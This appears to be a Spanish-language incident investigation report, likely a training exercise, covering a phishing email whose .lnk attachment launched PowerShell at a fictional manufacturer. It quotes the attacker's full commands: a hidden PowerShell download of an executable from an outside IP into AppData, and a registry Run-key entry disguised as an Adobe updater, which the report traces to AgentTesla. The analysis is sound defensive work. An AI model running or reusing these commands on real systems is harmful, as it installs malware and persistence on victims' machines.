## Informacion Inicial

Empresa: Contoso Manufacturing \
Fecha: 15 de junio del 2026 \
Hora: 8:17 \
Host: PC-FIN-07 \
Usuario: jperez \
Herramienta: Clowdstrike \
Severidad: High \
Clasificacion: Suspicious Process Chain \

## Investigación
Clowdstrike detecto el proceso:
explorer.exe -> powershell.exe -> cmd.exe -> reg.exe

## Evidencias
Investigando se encontro que powershell ejecuto el comando -ExecutionPolicy Bypass lo cual
levanta sospechas de un posible ataque

Posteriormente en cmd se ejecuto el comando reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run

Esto nos indica que estaba siendo agregado un nuevo programa al inicio automatico de Windows

## Hallazgos
El comando completo de reg fue: 
reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run ^ \
/v AdobeUpdater ^ \
/t REG_SZ ^ \
/d "C:\Users\jperez\AppData\Roaming\AdobeUpdate\updater.exe"

Parece que agrego el updater.exe al inicio automatico de Windows y no parece que TI haya echo algun 
tipo de cambio en los equipos

Segun Clowdstrike este fue el comando completo ejecutado en powershell:
powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -Command "Invoke-WebRequest http://185.233.55.18/update.exe 
-OutFile C:\Users\jperez\AppData\Roaming\AdobeUpdate\updater.exe"

Un InvokeRequest a una ip misteriosa desde la cual se descarga el archivo updater.exe y se ejecuto
sin mostrar la terminal en ningun momento lo que levanta aun mas las sospechas

Se consulto esa IP (185.233.55.18) con ayuda de Virus Total:
Detecciones: 58/72
Categoría: Malware Hosting
País: Rusia
Ultima Actividad: Hace 3 dias

Profundizando en las acciones del usuario parece ser que jperez recibio un correo a las 8:15
con el asunto "Factura pendiente de pago" con un archivo adjunto llamado: "Factura_Junio.pdf.lnk"
El usuario hizo doble clic que ocasiono el proceso sospechoso detectado por clowdstrike.

Haciendo uso de Splunk revisamos si los demas equipos habian sido afectados y no parecen haber 
mas equipos infectados

Investigando el archivo obtuivimos el hash mediante powershell con el comando:
Get-FileHash "C:\Users\jperez\AppData\Roaming\AdobeUpdate\updater.exe" y lo pasamos a
Virus Total

Detecciones: 63/72
Familia: AgentTesla

## Conclusión

La evidencia obtenida permitió concluir que el incidente correspondía a una campaña de 
phishing que utilizó un archivo .lnk para ejecutar PowerShell, descargar un ejecutable 
desde una IP con mala reputación y establecer persistencia mediante la clave Run del 
registro de Windows.

### Lo aprendido
- Un archivo con extension .lnk no solo funciona como acceso directo a aplicaciones si no que tambien puede ejecutar comandos
- El comando ExecutionPolicy Bypass permite que scripts se ejecuten sin restricciones
- Invoke-WebRequest sirve para hacer peticiones HTTP y HTTPS desde el powershell
- VirusTotal es una herramienta importante al permitir validar la reputadcion de archivos e IPs
- Es importante determinar el alcance del incidente para confirmar si existen otros equipos comprometidos, para esto nos ayuda Splunk
